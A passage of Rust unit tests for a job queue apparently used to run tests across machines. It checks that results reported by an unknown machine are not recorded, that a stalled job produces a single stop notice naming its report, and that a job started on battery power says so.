            let (q, _rx) = test_queue(b, dir.path(), None, true);
            let (mut heard, _answer) = add_heard(&q, "r1");
            hello(&q, "r1", true, 100);
            ready(&q, "r1", 8000, &[], &[], 100);
            let text = "u1 u1\nu2 u2\n";
            let (r, _plan) = listed_plan(b, &q, &mut heard, "m1", text, None, 1).await;
            let rows = json!([
                {"name": "u1::t", "verdict": "pass", "machine": "stranger"},
                {"name": "u2::t", "verdict": "pass", "machine": "r1"},
            ]);
            finished(
                &q,
                &r,
                json!({"verdict": "Pass", "wall_s": 1.0, "rows": rows}),
            );
            assert_eq!(
                q.core(|st| st.store.pass_count()),
                0,
                "a stranger's row is never a record"
            );
            let (r, _plan) = listed_plan(b, &q, &mut heard, "m2", text, None, 2).await;
            let mine = json!([
                {"name": "u1::t", "verdict": "pass", "machine": "r1"},
                {"name": "u2::t", "verdict": "pass", "machine": "r1"},
            ]);
            finished(
                &q,
                &r,
                json!({"verdict": "Pass", "wall_s": 1.0, "rows": mine}),
            );
            assert_eq!(q.core(|st| st.store.pass_count()), 2);
        })
    })
    .unwrap();
}

/// [D] pure (Task 33): a guard stop sends one notice that names the job, the rule and the report, once
#[test]
fn a_stop_writes_a_report_and_one_notice() {
    saman::entry(|b| {
        saman::entry(|_| {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, false);
            q.guard_stop_on_owner(
                "x1",
                "stuck (stall)",
                std::path::Path::new("/state/reports/100-x1.txt"),
            );
            let first = q.wait_notices_on_owner(100);
            assert_eq!(first.len(), 1, "{first:?}");
            assert_eq!(first[0].job, "x1");
            assert!(first[0].text.contains("stuck (stall)"), "{}", first[0].text);
            assert!(
                first[0].text.contains("/state/reports/100-x1.txt"),
                "{}",
                first[0].text
            );
            assert!(q.wait_notices_on_owner(101).is_empty(), "said once");
        })
        .unwrap();
    })
    .unwrap();
}

/// [D] pure (Task 33): a job that started on battery says so in `jobs why`
#[test]
fn a_job_started_on_battery_says_so_in_why() {
    saman::entry(|b| {
        saman::entry(|_| {
            let dir = tempfile::tempdir().unwrap();
            let (q, _rx) = test_queue(b, dir.path(), None, false);
            let m = forseti::MachineState {
                name: "local".into(),
                profile: forseti::Profile::Workstation,
                now: 100,
                boot_id: "b".into(),
                mem_total_mib: 32768,
                mem_available_mib: 20000,
                psi: Default::default(),
                disk_free_gb: 500,
                disk_total_gb: 1000,
                disk_unused_gib: 0,
                disk_health: Default::default(),
                on_ac: false,
                last_start: None,
                last_start_small: false,
                running: vec![],
                features: vec![],
                reachable: true,
                others: vec![],
                island: None,
            };
            let limits = super::super::local::local_limits(32768, 16).with_battery_ok(true);
            q.local.note_start("x1", &limits, &m);
            let lines = q.wait_lines_on_owner("x1", 100);
            assert!(lines.iter().any(|l| l.contains("on battery")), "{lines:?}");
            assert!(q.wait_lines_on_owner("x2", 100).is_empty());
        })
        .unwrap();
    })
    .unwrap();
}
